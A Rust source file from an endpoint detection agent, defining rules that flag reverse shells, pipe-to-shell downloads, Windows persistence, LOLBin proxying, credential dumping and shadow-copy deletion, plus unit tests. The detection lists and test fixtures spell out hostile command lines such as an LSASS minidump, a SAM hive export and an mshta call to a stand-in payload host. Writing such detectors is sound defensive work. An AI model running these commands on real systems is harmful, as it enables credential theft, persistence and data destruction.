//! Rule pre-filter.
//!
//! Rules are deterministic, fast, suspicion-pattern checks that run before
//! the (expensive) statistical baseline scorer and (very expensive) LLM
//! analyzer. Each Rule examines an Episode and optionally produces a
//! [`RuleHit`] explaining why it fired.
//!
//! Phase 3 ships three rules tuned for the ProcessExec event type:
//! [`ExecFromWritablePathRule`], [`ExecMissingExePathRule`],
//! [`ExecWithSuspiciousArgsRule`]. More land as we get more event types.

use serde::{Deserialize, Serialize};

use crate::episode::Episode;

/// Severity buckets. Used by the response engine to decide how aggressively
/// to gate further actions; not a literal CVSS score. `Deserialize` so
/// operator-configured rules can set it from TOML.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "lowercase")]
pub enum RuleSeverity {
    Info,
    Low,
    Medium,
    High,
}

impl RuleSeverity {
    /// The suspicion weight this severity contributes.
    ///
    /// The single definition of the band edges; the analyzer's
    /// aggregation and [`Self::from_weight`] both read it, so a change
    /// here cannot leave one of them behind.
    #[must_use]
    pub fn weight(self) -> f32 {
        match self {
            Self::Info => 0.1,
            Self::Low => 0.3,
            Self::Medium => 0.6,
            Self::High => 0.9,
        }
    }

    /// The band closest to a directly-scored finding.
    ///
    /// Some detections score themselves as a float rather than picking a
    /// band — a discovery burst is 0.75, which is neither Medium nor
    /// High. They still need to be reportable as a [`RuleHit`], because
    /// that is the only channel the alert rationale and the model prompt
    /// read. The float stays authoritative for `Verdict::suspicion`;
    /// this is the label that travels with it.
    /// A tie rounds **up** — 0.75 is equidistant from Medium and High and
    /// reports as High. Understating a finding is the worse of the two
    /// errors this can make.
    #[must_use]
    pub fn from_weight(w: f32) -> Self {
        [Self::High, Self::Medium, Self::Low, Self::Info]
            .into_iter()
            .min_by(|a, b| (a.weight() - w).abs().total_cmp(&(b.weight() - w).abs()))
            .unwrap_or(Self::Info)
    }
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct RuleHit {
    pub rule_id: &'static str,
    pub severity: RuleSeverity,
    pub reason: String,
}

/// A single deterministic check. Implementations are stateless by design.
pub trait Rule: Send + Sync {
    fn id(&self) -> &'static str;
    fn check(&self, episode: &Episode) -> Option<RuleHit>;
}

#[cfg(test)]
mod severity_tests {
    use super::*;

    #[test]
    fn a_directly_scored_finding_lands_in_the_nearest_band() {
        assert_eq!(RuleSeverity::from_weight(0.9), RuleSeverity::High);
        assert_eq!(RuleSeverity::from_weight(0.95), RuleSeverity::High);
        // A discovery burst scores 0.75 — nearer High than Medium.
        assert_eq!(RuleSeverity::from_weight(0.75), RuleSeverity::High);
        assert_eq!(RuleSeverity::from_weight(0.6), RuleSeverity::Medium);
        assert_eq!(RuleSeverity::from_weight(0.0), RuleSeverity::Info);
        // Out of range rather than panicking: clamps to the ends.
        assert_eq!(RuleSeverity::from_weight(-1.0), RuleSeverity::Info);
        assert_eq!(RuleSeverity::from_weight(9.0), RuleSeverity::High);
    }

    /// The band edges have one definition. If `weight` changes,
    /// `from_weight` must follow it rather than drifting.
    #[test]
    fn every_band_round_trips_through_its_own_weight() {
        for s in [
            RuleSeverity::Info,
            RuleSeverity::Low,
            RuleSeverity::Medium,
            RuleSeverity::High,
        ] {
            assert_eq!(RuleSeverity::from_weight(s.weight()), s);
        }
    }
}

/// Every rule id [`default_rules`] can produce.
///
/// These three are the oldest detections in the agent and were absent
/// from the registry until `rule_id` became a required field on an
/// alert. The consequence was quiet: they fired, they raised alerts, and
/// they appeared on no coverage map, moved no counter, and had no row in
/// `bowery_detections` — so "has the writable-path rule ever fired here"
/// returned nothing at all rather than a number.
#[must_use]
pub const fn rule_ids() -> &'static [&'static str] {
    &[
        "exec_from_writable_path",
        "exec_missing_exe_path",
        "exec_suspicious_args",
        "persist.windows_registry_run",
        "persist.windows_scheduled_task",
        "persist.windows_service_cli",
        "defense_evasion.windows_lolbin_proxy",
        "cred.windows_credential_dump",
        "impact.shadow_copy_deleted",
    ]
}

/// Run every rule against `episode`, collect hits.
pub fn evaluate_all(rules: &[Box<dyn Rule>], episode: &Episode) -> Vec<RuleHit> {
    rules.iter().filter_map(|r| r.check(episode)).collect()
}

// ---------------------------------------------------------------------------
// Built-in rules
// ---------------------------------------------------------------------------

/// Default Phase 3 rule set. Callers can extend or replace this.
pub fn default_rules() -> Vec<Box<dyn Rule>> {
    vec![
        Box::new(ExecFromWritablePathRule::default()),
        Box::new(ExecMissingExePathRule),
        Box::new(ExecWithSuspiciousArgsRule::default()),
        Box::new(WindowsRegistryRunCliRule),
        Box::new(WindowsScheduledTaskCliRule),
        Box::new(WindowsServiceCreateCliRule),
        Box::new(WindowsLolbinProxyRule),
        Box::new(WindowsCredentialDumpRule),
        Box::new(WindowsShadowCopyDeleteRule),
    ]
}

/// Fires when an exec'd binary lives under a path that's commonly
/// world-writable on standard Linux distributions: `/tmp`, `/var/tmp`,
/// `/dev/shm`. Legitimate uses exist (build pipelines, CI) but the signal
/// is high enough to warrant attention from later phases.
#[derive(Debug, Clone)]
pub struct ExecFromWritablePathRule {
    prefixes: Vec<&'static str>,
}

impl Default for ExecFromWritablePathRule {
    fn default() -> Self {
        Self {
            prefixes: vec![
                "/tmp/",
                "/var/tmp/",
                "/dev/shm/",
                "/private/tmp/",
                "/private/var/tmp/",
                "/var/folders/",
                "/private/var/folders/",
            ],
        }
    }
}

impl Rule for ExecFromWritablePathRule {
    fn id(&self) -> &'static str {
        "exec_from_writable_path"
    }

    fn check(&self, episode: &Episode) -> Option<RuleHit> {
        let path = episode.root.exe_path.as_deref()?;
        let path_str = path.to_string_lossy();
        if let Some(prefix) = self.prefixes.iter().find(|p| path_str.starts_with(*p)) {
            return Some(RuleHit {
                rule_id: self.id(),
                severity: RuleSeverity::Medium,
                reason: format!("exec from world-writable path {prefix} ({path_str})"),
            });
        }
        // Windows user/world-writable staging & temp trees.
        if path_str.contains('\\') || (path_str.len() >= 3 && path_str.as_bytes()[1] == b':') {
            let norm = path_str
                .trim_start_matches(r"\\?\")
                .replace('\\', "/")
                .to_ascii_lowercase();
            let after_drive = if norm.len() >= 2 && norm.as_bytes()[1] == b':' {
                &norm[2..]
            } else {
                norm.as_str()
            };
            for win_writable in [
                "/appdata/local/temp/",
                "/windows/temp/",
                "/temp/",
                "/users/public/",
            ] {
                if after_drive.starts_with(win_writable)
                    || (win_writable == "/appdata/local/temp/"
                        && after_drive.starts_with("/users/")
                        && after_drive.contains(win_writable))
                {
                    return Some(RuleHit {
                        rule_id: self.id(),
                        severity: RuleSeverity::Medium,
                        reason: format!(
                            "exec from writable Windows staging/temp path {win_writable} ({path_str})"
                        ),
                    });
                }
            }
        }
        None
    }
}

/// Fires when ProcessExec arrives without a resolved exe path. Usually
/// means the kernel-side enrichment couldn't follow `/proc/<pid>/exe` —
/// either because the process exited very quickly, or because it's in a
/// namespace we couldn't traverse. Either case is worth surfacing because
/// it blinds the rest of the pipeline.
#[derive(Debug, Clone, Copy, Default)]
pub struct ExecMissingExePathRule;

impl Rule for ExecMissingExePathRule {
    fn id(&self) -> &'static str {
        "exec_missing_exe_path"
    }

    fn check(&self, episode: &Episode) -> Option<RuleHit> {
        let Some(path) = episode.root.exe_path.as_deref() else {
            return Some(RuleHit {
                rule_id: self.id(),
                severity: RuleSeverity::Low,
                reason: format!(
                    "ProcessExec for pid {} has no exe_path; downstream enrichment will be blind",
                    episode.root.pid
                ),
            });
        };
        let path_str = path.to_string_lossy();
        if path_str.ends_with(" (deleted)")
            || path_str.starts_with("/memfd:")
            || path_str.starts_with("memfd:")
        {
            return Some(RuleHit {
                rule_id: self.id(),
                severity: RuleSeverity::High,
                reason: format!(
                    "ProcessExec for pid {} runs from unlinked or anonymous memory-backed binary ({path_str})",
                    episode.root.pid
                ),
            });
        }
        None
    }
}

/// Fires when argv contains classic foothold patterns: interactive shell
/// (`bash -i`, `sh -i`), reverse shell helpers (`nc -e`, `bash -c '...'`),
/// pipe-to-shell idioms (`curl | sh`).
#[derive(Debug, Clone)]
pub struct ExecWithSuspiciousArgsRule {
    /// Substrings checked against the joined argv. Lowercase comparison.
    needles: Vec<&'static str>,
}

impl Default for ExecWithSuspiciousArgsRule {
    fn default() -> Self {
        Self {
            needles: vec![
                "bash -i",
                "sh -i",
                "/bin/bash -i",
                " -e /bin/sh",
                " -e /bin/bash",
                "curl | sh",
                "wget | sh",
                "curl | bash",
                "wget | bash",
                "-encodedcommand",
                " -enc ",
                "frombase64string(",
                "invoke-expression",
                "downloadstring(",
                "certutil -urlcache",
                "regsvr32 /s /n /u /i:http",
            ],
        }
    }
}

impl Rule for ExecWithSuspiciousArgsRule {
    fn id(&self) -> &'static str {
        "exec_suspicious_args"
    }

    fn check(&self, episode: &Episode) -> Option<RuleHit> {
        if episode.root.args.is_empty() {
            return None;
        }
        let joined = episode.root.args.join(" ").to_lowercase();
        let hit = self.needles.iter().find(|n| joined.contains(*n))?;
        Some(RuleHit {
            rule_id: self.id(),
            severity: RuleSeverity::High,
            reason: format!("suspicious argv pattern: {hit}"),
        })
    }
}

// ---------------------------------------------------------------------------
// Windows behavioral rules
// ---------------------------------------------------------------------------

fn episode_tool_and_lower_args(episode: &Episode) -> (Vec<String>, String) {
    let exe = episode.root.exe_path.as_deref().map_or_else(
        || episode.root.comm.clone(),
        |p| p.to_string_lossy().into_owned(),
    );
    let tools = crate::invocation::normalized_tool_names(&exe, &episode.root.args);
    let joined = episode
        .root
        .args
        .iter()
        .skip(1)
        .map(|s| s.to_ascii_lowercase())
        .collect::<Vec<_>>()
        .join(" ");
    (tools, joined)
}

/// Fires on `reg.exe add` writing Windows Registry logon/autostart keys
/// (`CurrentVersion\Run`, `RunOnce`, `Policies\Explorer\Run`, `Winlogon`).
/// Read-only `reg query` invocations never fire.
#[derive(Debug, Clone, Copy, Default)]
pub struct WindowsRegistryRunCliRule;

impl Rule for WindowsRegistryRunCliRule {
    fn id(&self) -> &'static str {
        "persist.windows_registry_run"
    }

    fn check(&self, episode: &Episode) -> Option<RuleHit> {
        let (tools, args) = episode_tool_and_lower_args(episode);
        let is_reg = tools.iter().any(|t| t == "reg");
        if !is_reg || (!args.starts_with("add ") && !args.contains(" add ")) {
            return None;
        }
        let key_hit = [
            r"\currentversion\run",
            r"\currentversion\runonce",
            r"\policies\explorer\run",
            r"\currentversion\winlogon",
        ]
        .into_iter()
        .find(|k| args.contains(*k))?;
        Some(RuleHit {
            rule_id: self.id(),
            severity: RuleSeverity::High,
            reason: format!("`reg add` modified Windows logon persistence key ({key_hit})"),
        })
    }
}

/// Fires on `schtasks.exe /create` registering a scheduled task from the CLI.
/// Read-only `schtasks /query` never fires.
#[derive(Debug, Clone, Copy, Default)]
pub struct WindowsScheduledTaskCliRule;

impl Rule for WindowsScheduledTaskCliRule {
    fn id(&self) -> &'static str {
        "persist.windows_scheduled_task"
    }

    fn check(&self, episode: &Episode) -> Option<RuleHit> {
        let (tools, _args) = episode_tool_and_lower_args(episode);
        if !tools.iter().any(|t| t == "schtasks") {
            return None;
        }
        let is_create = episode
            .root
            .args
            .iter()
            .skip(1)
            .any(|a| a.eq_ignore_ascii_case("/create") || a.eq_ignore_ascii_case("-create"));
        is_create.then(|| RuleHit {
            rule_id: self.id(),
            severity: RuleSeverity::High,
            reason: "`schtasks /create` registered a Windows scheduled task".to_string(),
        })
    }
}

/// Fires on `sc.exe create` or PowerShell `New-Service` installing a new Windows service.
#[derive(Debug, Clone, Copy, Default)]
pub struct WindowsServiceCreateCliRule;

impl Rule for WindowsServiceCreateCliRule {
    fn id(&self) -> &'static str {
        "persist.windows_service_cli"
    }

    fn check(&self, episode: &Episode) -> Option<RuleHit> {
        let (tools, args) = episode_tool_and_lower_args(episode);
        if tools.iter().any(|t| t == "sc") {
            let mut ops = episode.root.args.iter().skip(1).peekable();
            if ops.peek().is_some_and(|s| s.starts_with(r"\\")) {
                let _ = ops.next();
            }
            if ops.next().is_some_and(|v| v.eq_ignore_ascii_case("create")) {
                return Some(RuleHit {
                    rule_id: self.id(),
                    severity: RuleSeverity::High,
                    reason: "`sc create` registered a new Windows SCM service".to_string(),
                });
            }
        }
        if tools.iter().any(|t| t == "powershell" || t == "pwsh") && args.contains("new-service") {
            return Some(RuleHit {
                rule_id: self.id(),
                severity: RuleSeverity::High,
                reason: "PowerShell `New-Service` registered a new Windows SCM service".to_string(),
            });
        }
        None
    }
}

/// Fires when signed Windows system binaries (`mshta`, `rundll32`, `regsvr32`,
/// `msiexec`) proxy execution of remote URLs or inline scriptlets.
#[derive(Debug, Clone, Copy, Default)]
pub struct WindowsLolbinProxyRule;

impl Rule for WindowsLolbinProxyRule {
    fn id(&self) -> &'static str {
        "defense_evasion.windows_lolbin_proxy"
    }

    fn check(&self, episode: &Episode) -> Option<RuleHit> {
        let (tools, args) = episode_tool_and_lower_args(episode);
        if tools.iter().any(|t| t == "mshta")
            && ["http://", "https://", "javascript:", "vbscript:"]
                .into_iter()
                .any(|p| args.contains(p))
        {
            return Some(RuleHit {
                rule_id: self.id(),
                severity: RuleSeverity::High,
                reason: "`mshta` executed a remote URL or inline scriptlet".to_string(),
            });
        }
        if tools.iter().any(|t| t == "rundll32")
            && (args.contains("javascript:") || args.contains("mshtml,runhtmlapplication"))
        {
            return Some(RuleHit {
                rule_id: self.id(),
                severity: RuleSeverity::High,
                reason: "`rundll32` proxied scriptlet execution via `javascript:` / `mshtml`"
                    .to_string(),
            });
        }
        if tools.iter().any(|t| t == "regsvr32")
            && (args.contains("/i:http") || args.contains("scrobj.dll"))
        {
            return Some(RuleHit {
                rule_id: self.id(),
                severity: RuleSeverity::High,
                reason: "`regsvr32` proxied SCT scriptlet execution (`scrobj.dll` / `/i:http`)"
                    .to_string(),
            });
        }
        if tools.iter().any(|t| t == "msiexec")
            && (args.contains("/q") || args.contains("-q"))
            && (args.contains("http://") || args.contains("https://"))
        {
            return Some(RuleHit {
                rule_id: self.id(),
                severity: RuleSeverity::High,
                reason: "quiet `msiexec` invoked against a remote HTTP/HTTPS package URL"
                    .to_string(),
            });
        }
        None
    }
}

/// Fires on CLI credential-dumping invocations targeting LSASS process memory,
/// SAM/SECURITY/SYSTEM registry hives, or Active Directory NTDS.dit (`ifm`).
#[derive(Debug, Clone, Copy, Default)]
pub struct WindowsCredentialDumpRule;

impl Rule for WindowsCredentialDumpRule {
    fn id(&self) -> &'static str {
        "cred.windows_credential_dump"
    }

    fn check(&self, episode: &Episode) -> Option<RuleHit> {
        let (tools, args) = episode_tool_and_lower_args(episode);
        if tools.iter().any(|t| t == "rundll32")
            && args.contains("comsvcs")
            && args.contains("minidump")
        {
            return Some(RuleHit {
                rule_id: self.id(),
                severity: RuleSeverity::High,
                reason: "`rundll32 comsvcs.dll MiniDump` credential dump invocation".to_string(),
            });
        }
        if tools.iter().any(|t| t == "reg")
            && (args.starts_with("save ") || args.contains(" save "))
            && [
                r"hklm\sam",
                r"hklm\security",
                r"hklm\system",
                r"hkey_local_machine\sam",
                r"hkey_local_machine\security",
            ]
            .into_iter()
            .any(|h| args.contains(h))
        {
            return Some(RuleHit {
                rule_id: self.id(),
                severity: RuleSeverity::High,
                reason: "`reg save` exported local account/secret registry hive (`SAM`/`SECURITY`/`SYSTEM`)".to_string(),
            });
        }
        if tools.iter().any(|t| t == "ntdsutil") && args.contains("ifm") {
            return Some(RuleHit {
                rule_id: self.id(),
                severity: RuleSeverity::High,
                reason: "`ntdsutil ... ifm` Active Directory `ntds.dit` credential extraction"
                    .to_string(),
            });
        }
        if tools.iter().any(|t| {
            matches!(
                t.as_str(),
                "procdump" | "procdump64" | "createdump" | "sqldumper"
            )
        }) && args.contains("lsass")
        {
            return Some(RuleHit {
                rule_id: self.id(),
                severity: RuleSeverity::High,
                reason: "process memory dumper invoked targeting `lsass`".to_string(),
            });
        }
        if args.contains("sekurlsa::") || args.contains("lsadump::") {
            return Some(RuleHit {
                rule_id: self.id(),
                severity: RuleSeverity::High,
                reason: "Mimikatz `sekurlsa::` / `lsadump::` credential extraction argument"
                    .to_string(),
            });
        }
        None
    }
}

/// Fires on ransomware / destructive recovery-inhibition commands deleting
/// Volume Shadow Copies (`vssadmin`, `wmic`, `wbadmin`) or disabling boot recovery (`bcdedit`).
#[derive(Debug, Clone, Copy, Default)]
pub struct WindowsShadowCopyDeleteRule;

impl Rule for WindowsShadowCopyDeleteRule {
    fn id(&self) -> &'static str {
        "impact.shadow_copy_deleted"
    }

    fn check(&self, episode: &Episode) -> Option<RuleHit> {
        let (tools, args) = episode_tool_and_lower_args(episode);
        if tools.iter().any(|t| t == "vssadmin")
            && ((args.contains("delete") && args.contains("shadows"))
                || (args.contains("resize") && args.contains("shadowstorage")))
        {
            return Some(RuleHit {
                rule_id: self.id(),
                severity: RuleSeverity::High,
                reason: "`vssadmin` deleted or shrank Volume Shadow Copies".to_string(),
            });
        }
        if tools.iter().any(|t| t == "wmic")
            && args.contains("shadowcopy")
            && args.contains("delete")
        {
            return Some(RuleHit {
                rule_id: self.id(),
                severity: RuleSeverity::High,
                reason: "`wmic shadowcopy delete` removed Volume Shadow Copies".to_string(),
            });
        }
        if tools.iter().any(|t| t == "wbadmin")
            && args.contains("delete")
            && (args.contains("catalog") || args.contains("backup"))
        {
            return Some(RuleHit {
                rule_id: self.id(),
                severity: RuleSeverity::High,
                reason: "`wbadmin delete` destroyed Windows backup catalog/state".to_string(),
            });
        }
        if tools.iter().any(|t| t == "bcdedit")
            && ((args.contains("recoveryenabled") && args.contains("no"))
                || (args.contains("bootstatuspolicy") && args.contains("ignoreallfailures")))
        {
            return Some(RuleHit {
                rule_id: self.id(),
                severity: RuleSeverity::High,
                reason: "`bcdedit` disabled Windows automatic boot recovery".to_string(),
            });
        }
        None
    }
}

// ---------------------------------------------------------------------------
// Operator-defined rules
// ---------------------------------------------------------------------------

/// An operator-configured process detection (`[monitor] process_rules` in
/// the agent config), layered onto [`default_rules`].
///
/// Every matcher that is `Some` must hit (AND semantics); the agent rejects
/// an all-`None` rule at load so it can never match every exec. Matching is
/// case-sensitive and deliberately simple — prefix on `exe_path`, exact on
/// `comm`, substring on any argv element — so an operator can predict
/// exactly what fires without learning a query language.
///
/// `id` is `&'static str` to satisfy [`RuleHit`]; the agent leaks the
/// configured id once at construction (rules live for the process lifetime).
#[derive(Debug, Clone)]
pub struct OperatorProcessRule {
    id: &'static str,
    exe_prefix: Option<String>,
    comm: Option<String>,
    arg_substr: Option<String>,
    severity: RuleSeverity,
}

impl OperatorProcessRule {
    pub fn new(
        id: &'static str,
        exe_prefix: Option<String>,
        comm: Option<String>,
        arg_substr: Option<String>,
        severity: RuleSeverity,
    ) -> Self {
        Self {
            id,
            exe_prefix,
            comm,
            arg_substr,
            severity,
        }
    }
}

impl Rule for OperatorProcessRule {
    fn id(&self) -> &'static str {
        self.id
    }

    fn check(&self, episode: &Episode) -> Option<RuleHit> {
        let mut why: Vec<String> = Vec::new();

        if let Some(prefix) = &self.exe_prefix {
            let path = episode.root.exe_path.as_deref()?;
            if !path.to_string_lossy().starts_with(prefix.as_str()) {
                return None;
            }
            why.push(format!("exe_prefix={prefix}"));
        }
        if let Some(comm) = &self.comm {
            if episode.root.comm != *comm {
                return None;
            }
            why.push(format!("comm={comm}"));
        }
        if let Some(needle) = &self.arg_substr {
            if !episode
                .root
                .args
                .iter()
                .any(|a| a.contains(needle.as_str()))
            {
                return None;
            }
            why.push(format!("arg_substr={needle}"));
        }

        // An all-`None` rule would match everything; the agent rejects that
        // at config load, but stay defensive here too.
        if why.is_empty() {
            return None;
        }

        Some(RuleHit {
            rule_id: self.id,
            severity: self.severity,
            reason: format!("operator rule matched ({})", why.join(", ")),
        })
    }
}

#[cfg(test)]
mod tests {
    use std::path::PathBuf;
    use std::time::SystemTime;

    use bowery_events::ProcessExec;

    use super::*;

    fn make_exec(args: Vec<&str>, exe: Option<&str>) -> Episode {
        Episode::from_exec(ProcessExec {
            pid: 1234,
            ppid: 1,
            parent_comm: String::new(),
            uid: 1000,
            comm: "x".into(),
            exe_path: exe.map(PathBuf::from),
            args: args.into_iter().map(String::from).collect(),
            ts: SystemTime::UNIX_EPOCH,
        })
    }

    #[test]
    fn writable_path_fires_on_tmp() {
        let r = ExecFromWritablePathRule::default();
        let ep = make_exec(vec!["x"], Some("/tmp/payload"));
        let hit = r.check(&ep).expect("should fire");
        assert_eq!(hit.rule_id, "exec_from_writable_path");
        assert_eq!(hit.severity, RuleSeverity::Medium);
        assert!(hit.reason.contains("/tmp/"));
    }

    #[test]
    fn writable_path_does_not_fire_on_distro_path() {
        let r = ExecFromWritablePathRule::default();
        let ep = make_exec(vec!["x"], Some("/usr/bin/curl"));
        assert!(r.check(&ep).is_none());
    }

    #[test]
    fn missing_exe_path_fires() {
        let r = ExecMissingExePathRule;
        let ep = make_exec(vec!["x"], None);
        let hit = r.check(&ep).expect("should fire");
        assert_eq!(hit.rule_id, "exec_missing_exe_path");
        assert_eq!(hit.severity, RuleSeverity::Low);
    }

    #[test]
    fn missing_exe_path_silent_when_present() {
        let r = ExecMissingExePathRule;
        let ep = make_exec(vec!["x"], Some("/usr/bin/curl"));
        assert!(r.check(&ep).is_none());
    }

    #[test]
    fn missing_exe_path_fires_high_on_deleted_or_memfd_binary() {
        let r = ExecMissingExePathRule;
        for p in ["/memfd:payload (deleted)", "/tmp/dropper (deleted)"] {
            let ep = make_exec(vec!["x"], Some(p));
            let hit = r.check(&ep).expect("deleted/memfd binary must fire");
            assert_eq!(hit.rule_id, "exec_missing_exe_path");
            assert_eq!(hit.severity, RuleSeverity::High);
        }
    }

    #[test]
    fn suspicious_args_detects_bash_dash_i() {
        let r = ExecWithSuspiciousArgsRule::default();
        let ep = make_exec(vec!["bash", "-i"], Some("/bin/bash"));
        let hit = r.check(&ep).expect("should fire");
        assert_eq!(hit.severity, RuleSeverity::High);
    }

    #[test]
    fn suspicious_args_silent_for_normal_invocation() {
        let r = ExecWithSuspiciousArgsRule::default();
        let ep = make_exec(vec!["curl", "https://example.com/"], Some("/usr/bin/curl"));
        assert!(r.check(&ep).is_none());
    }

    #[test]
    fn evaluate_all_collects_multiple_hits() {
        let rules = default_rules();
        // tmp + suspicious args together
        let ep = make_exec(vec!["bash", "-i"], Some("/tmp/x"));
        let hits = evaluate_all(&rules, &ep);
        assert_eq!(hits.len(), 2);
        let ids: Vec<_> = hits.iter().map(|h| h.rule_id).collect();
        assert!(ids.contains(&"exec_from_writable_path"));
        assert!(ids.contains(&"exec_suspicious_args"));
    }

    fn make_exec_comm(comm: &str, args: Vec<&str>, exe: Option<&str>) -> Episode {
        Episode::from_exec(ProcessExec {
            pid: 42,
            ppid: 1,
            parent_comm: String::new(),
            uid: 1000,
            comm: comm.into(),
            exe_path: exe.map(PathBuf::from),
            args: args.into_iter().map(String::from).collect(),
            ts: SystemTime::UNIX_EPOCH,
        })
    }

    #[test]
    fn operator_rule_matchers_are_anded() {
        // exe_prefix AND comm AND arg_substr — all must hit.
        let r = OperatorProcessRule::new(
            "netcat-exec",
            Some("/usr/bin/nc".to_string()),
            Some("nc".to_string()),
            Some("-e".to_string()),
            RuleSeverity::High,
        );

        let hit = r
            .check(&make_exec_comm(
                "nc",
                vec!["nc", "-e", "/bin/sh"],
                Some("/usr/bin/nc"),
            ))
            .expect("all three matchers hit");
        assert_eq!(hit.rule_id, "netcat-exec");
        assert_eq!(hit.severity, RuleSeverity::High);

        // Each individual mismatch suppresses the hit.
        assert!(
            r.check(&make_exec_comm(
                "nc",
                vec!["nc", "-e"],
                Some("/usr/bin/curl")
            ))
            .is_none(),
            "exe_prefix mismatch must not fire"
        );
        assert!(
            r.check(&make_exec_comm(
                "curl",
                vec!["nc", "-e"],
                Some("/usr/bin/nc")
            ))
            .is_none(),
            "comm mismatch must not fire"
        );
        assert!(
            r.check(&make_exec_comm("nc", vec!["nc", "-l"], Some("/usr/bin/nc")))
                .is_none(),
            "arg_substr mismatch must not fire"
        );
    }

    #[test]
    fn operator_rule_with_single_matcher_fires() {
        let r = OperatorProcessRule::new(
            "any-nc",
            None,
            Some("nc".to_string()),
            None,
            RuleSeverity::Medium,
        );
        let hit = r
            .check(&make_exec_comm("nc", vec!["nc"], Some("/usr/bin/nc")))
            .expect("comm-only rule fires");
        assert_eq!(hit.severity, RuleSeverity::Medium);
        assert!(r.check(&make_exec_comm("ls", vec!["ls"], None)).is_none());
    }

    #[test]
    fn operator_rule_exe_prefix_requires_known_exe_path() {
        // exe_path None must not panic or match an exe_prefix rule.
        let r = OperatorProcessRule::new(
            "exe-only",
            Some("/usr/bin/".to_string()),
            None,
            None,
            RuleSeverity::High,
        );
        assert!(r.check(&make_exec_comm("x", vec!["x"], None)).is_none());
    }

    #[test]
    fn windows_behavioral_rules_fire_on_attacks_and_ignore_benign_queries() {
        let rules = default_rules();
        let ids_for = |exe: &str, argv: Vec<&str>| -> Vec<&'static str> {
            let ep = make_exec(argv, Some(exe));
            evaluate_all(&rules, &ep)
                .into_iter()
                .map(|h| h.rule_id)
                .collect()
        };

        // 1. Shadow copy deletion fires; `vssadmin list shadows` does NOT.
        assert!(
            ids_for(
                r"C:\Windows\System32\vssadmin.exe",
                vec!["vssadmin.exe", "Delete", "Shadows", "/All", "/Quiet"]
            )
            .contains(&"impact.shadow_copy_deleted")
        );
        assert!(
            !ids_for(
                r"C:\Windows\System32\vssadmin.exe",
                vec!["vssadmin.exe", "list", "shadows"]
            )
            .contains(&"impact.shadow_copy_deleted")
        );

        // 2. Credential dump (`comsvcs.dll MiniDump` and `reg save HKLM\SAM`) fires; `reg query` does NOT.
        assert!(
            ids_for(
                r"C:\Windows\System32\rundll32.exe",
                vec![
                    "rundll32.exe",
                    r"C:\Windows\System32\comsvcs.dll",
                    "MiniDump",
                    "624",
                    r"C:\Temp\lsass.dmp",
                    "full"
                ]
            )
            .contains(&"cred.windows_credential_dump")
        );
        assert!(
            ids_for(
                r"C:\Windows\System32\reg.exe",
                vec!["reg.exe", "save", r"HKLM\SAM", r"C:\Temp\sam.hiv"]
            )
            .contains(&"cred.windows_credential_dump")
        );
        assert!(
            !ids_for(
                r"C:\Windows\System32\reg.exe",
                vec!["reg.exe", "query", r"HKLM\SAM"]
            )
            .contains(&"cred.windows_credential_dump")
        );

        // 3. LOLBin proxy (`mshta https://...`) fires; benign local `msiexec /i app.msi` does NOT.
        assert!(
            ids_for(
                r"C:\Windows\System32\mshta.exe",
                vec!["mshta.exe", "https://evil.example/payload.hta"]
            )
            .contains(&"defense_evasion.windows_lolbin_proxy")
        );
        assert!(
            !ids_for(
                r"C:\Windows\System32\msiexec.exe",
                vec!["msiexec.exe", "/i", r"C:\Installers\legit.msi"]
            )
            .contains(&"defense_evasion.windows_lolbin_proxy")
        );
    }

    #[test]
    fn windows_autostart_cli_rules_fire_on_creates_and_ignore_queries() {
        let rules = default_rules();
        let ids_for = |exe: &str, argv: Vec<&str>| -> Vec<&'static str> {
            let ep = make_exec(argv, Some(exe));
            evaluate_all(&rules, &ep)
                .into_iter()
                .map(|h| h.rule_id)
                .collect()
        };

        // 4. Autostart CLI (`reg add ...\Run`, `schtasks /create`, `sc create`) fires; queries do NOT.
        assert!(
            ids_for(
                r"C:\Windows\System32\reg.exe",
                vec![
                    "reg.exe",
                    "add",
                    r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run",
                    "/v",
                    "Updater",
                    "/d",
                    r"C:\Users\Public\u.exe"
                ]
            )
            .contains(&"persist.windows_registry_run")
        );
        assert!(
            !ids_for(
                r"C:\Windows\System32\reg.exe",
                vec![
                    "reg.exe",
                    "query",
                    r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run"
                ]
            )
            .contains(&"persist.windows_registry_run")
        );
        assert!(
            ids_for(
                r"C:\Windows\System32\schtasks.exe",
                vec![
                    "schtasks.exe",
                    "/Create",
                    "/TN",
                    "Maint",
                    "/TR",
                    "cmd.exe /c whoami",
                    "/SC",
                    "ONLOGON"
                ]
            )
            .contains(&"persist.windows_scheduled_task")
        );
        assert!(
            !ids_for(
                r"C:\Windows\System32\schtasks.exe",
                vec!["schtasks.exe", "/query"]
            )
            .contains(&"persist.windows_scheduled_task")
        );
        assert!(
            ids_for(
                r"C:\Windows\System32\sc.exe",
                vec![
                    "sc.exe",
                    "create",
                    "EvilSvc",
                    r"binPath= C:\Users\Public\svc.exe"
                ]
            )
            .contains(&"persist.windows_service_cli")
        );
    }
}
